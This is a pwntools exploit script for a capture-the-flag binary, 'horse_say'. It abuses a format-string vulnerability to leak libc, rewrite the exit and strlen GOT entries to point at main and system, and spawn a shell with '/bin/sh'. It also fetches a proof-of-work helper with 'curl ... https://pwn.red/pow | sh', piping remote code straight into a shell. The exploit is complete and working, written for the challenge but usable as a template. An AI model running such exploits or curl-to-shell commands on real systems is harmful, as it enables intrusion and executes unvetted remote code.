from pwn import *
import sys
from subprocess import check_output, CalledProcessError
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./horse_say_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()
def solve_pow_with_pwnred(token: str, timeout=30) -> str:
    """
    Runs: curl -sSfL https://pwn.red/pow | sh -s <token>
    Returns the solution string (stripped), or raises CalledProcessError on failure.
    """
    # build command string and execute via shell (the pwn.red helper expects to be run via sh)
    cmd = f"curl -sSfL https://pwn.red/pow | sh -s {token}"
    out = check_output(cmd, shell=True, timeout=timeout)
    out = out.decode(errors='ignore').strip()
    # helper might print only the solution or also a 'solution: ...' line; extract last token-like thing
    # assume solution is ASCII no-spaces, so take last whitespace-separated token
    if not out:
        raise CalledProcessError(1, cmd, output=out.encode())
    sol = out.split()[-1].strip()
    return sol

def attempt_solve_pow_from_stream(p):
    """
    Read a few lines from the remote process 'p' to find a POW token like:
      s.AAAAAw==.QJ5cUbKWnS5JWbCV1z9EyA==
    If found, call pwn.red helper and send the solution back.
    """
    # read up to N lines / bytes searching for token
    token_re = re.compile(rb'(s\.[A-Za-z0-9+/=]+\.[A-Za-z0-9+/=]+)')
    data = b""
    for _ in range(12):  # try up to 12 recv attempts
        try:
            chunk = p.recv(timeout=2)
            if not chunk:
                break
            data += chunk
        except EOFError:
            break
        except Exception:
            # ignore timeouts etc and continue reading
            pass
        m = token_re.search(data)
        if m:
            token = m.group(1).decode()
            log.info(f"Found POW token: {token}")
            try:
                sol = solve_pow_with_pwnred(token)
                log.info(f"POW solver returned: {sol}")
                # send the solution to remote
                p.sendline(sol.encode())
                return True
            except CalledProcessError as e:
                log.warning(f"POW helper failed (CalledProcessError): {e}; helper output: {getattr(e, 'output', b'').decode(errors='ignore')}")
                return False
            except Exception as e:
                log.warning(f"POW helper failed: {e}")
                return False
    # no token found
    return False

def main():
    if len(sys.argv) == 3:
        attempt_solve_pow_from_stream(chall)
    main = 0xD9
    exit_got = 0x404048
    strlen_got = 0x404010
    payload = b'%143$p'
    payload += b'%' + str(main - 0xe).encode() + b'c'
    payload += b'%20$hhn'
    payload += b'%' + str(0x112 - 0xd9).encode() + b'c'
    payload += b'%21$hhn'
    payload += b'\x00' * (0x40 - len(payload))
    payload += p(exit_got)
    payload += p(exit_got + 1)
    sla(b'Say something: ', payload)
    chall.recvuntil(b'< ')
    libc.address = int(chall.recv(14), 16) - 0x2a1ca
    log.info(f'Libc base address: {hex(libc.address)}')
    payload = b''
    data = []
    last = 0
    for i in range(3):
        numbyte = ((libc.sym['system'] >> (i * 8)) & 0xff)
        if numbyte < (last & 0xff):
            numbyte += 0x100
        print(hex(numbyte))
        numbyte -= (last & 0xff)
        payload += b'%' + str(numbyte).encode() + b'c'
        payload += b'%' + str(21 + i).encode() + b'$hhn'
        last += numbyte

    payload += b'\x00' * (0x48 - len(payload))
    for i in range(3):
        payload += p(strlen_got + i)
    sla(b'Say something: ', payload)
    sla(b'Say something: ', b'/bin/sh\x00')
    check()

if __name__ == "__main__":
    main()
